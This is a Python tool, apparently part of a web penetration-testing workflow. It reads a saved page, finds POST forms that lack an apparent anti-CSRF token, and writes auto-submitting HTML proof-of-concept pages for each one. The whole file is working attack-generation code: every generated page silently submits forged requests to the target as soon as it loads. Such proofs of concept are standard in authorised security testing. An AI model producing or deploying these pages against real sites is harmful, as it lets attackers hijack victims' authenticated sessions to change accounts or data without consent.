#!/usr/bin/env python3
"""Generate auto-submitting CSRF PoC HTML files from a run's saved index.html."""

import html
import os
import re
import sys
from html.parser import HTMLParser
from urllib.parse import urljoin

CSRF_HINTS = (
    "csrf", "authenticity_token", "__requestverification",
    "nonce", "xsrf", "_token", "requesttoken", "antiforgery",
)


class Forms(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms = []
        self._cur = None

    def handle_starttag(self, tag, attrs):
        a = {k.lower(): (v or "") for k, v in attrs}
        if tag == "form":
            self._cur = {"attrs": a, "fields": []}
            self.forms.append(self._cur)
        elif tag in ("input", "textarea", "select") and self._cur is not None:
            self._cur["fields"].append(a)

    def handle_endtag(self, tag):
        if tag == "form":
            self._cur = None


def page_url(run_dir):
    sm = os.path.join(run_dir, "SUMMARY.md")
    if os.path.isfile(sm):
        with open(sm, encoding="utf-8", errors="replace") as fh:
            for line in fh:
                m = re.match(r"- \*\*Target:\*\* (\S+)", line)
                if m:
                    return m.group(1)
    return "http://TARGET/"


def main(argv):
    if len(argv) != 2:
        print("usage: csrf_poc.py <web-run-dir> <out-dir>", file=sys.stderr)
        return 2
    run_dir, out_dir = argv
    idx = os.path.join(run_dir, "index.html")
    if not os.path.isfile(idx):
        print("no index.html in the run", file=sys.stderr)
        return 1

    base = page_url(run_dir)
    parser = Forms()
    try:
        with open(idx, encoding="utf-8", errors="replace") as fh:
            parser.feed(fh.read())
    except Exception:
        pass

    os.makedirs(out_dir, exist_ok=True)
    written = 0
    for i, form in enumerate(parser.forms, 1):
        method = (form["attrs"].get("method") or "GET").upper()
        if method == "GET":
            continue
        if any(any(h in (f.get("name", "") + f.get("id", "")).lower() for h in CSRF_HINTS) for f in form["fields"]):
            continue
        action = urljoin(base, form["attrs"].get("action", "") or base)
        inputs = []
        for f in form["fields"]:
            name = f.get("name")
            if not name:
                continue
            val = f.get("value", "")
            inputs.append(
                f'    <input type="hidden" name="{html.escape(name, quote=True)}" '
                f'value="{html.escape(val, quote=True)}">'
            )
        poc = f"""<!DOCTYPE html>
<html><body onload="document.forms[0].submit()">
  <form action="{html.escape(action, quote=True)}" method="POST">
{os.linesep.join(inputs)}
  </form>
  <p>Submitting CSRF PoC for form #{i}&hellip;</p>
</body></html>
"""
        path = os.path.join(out_dir, f"csrf_form{i}.html")
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(poc)
        written += 1
        print(f"[+] {path}")

    if not written:
        print("[*] no CSRF-susceptible POST forms (all GET or already token-protected)")
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
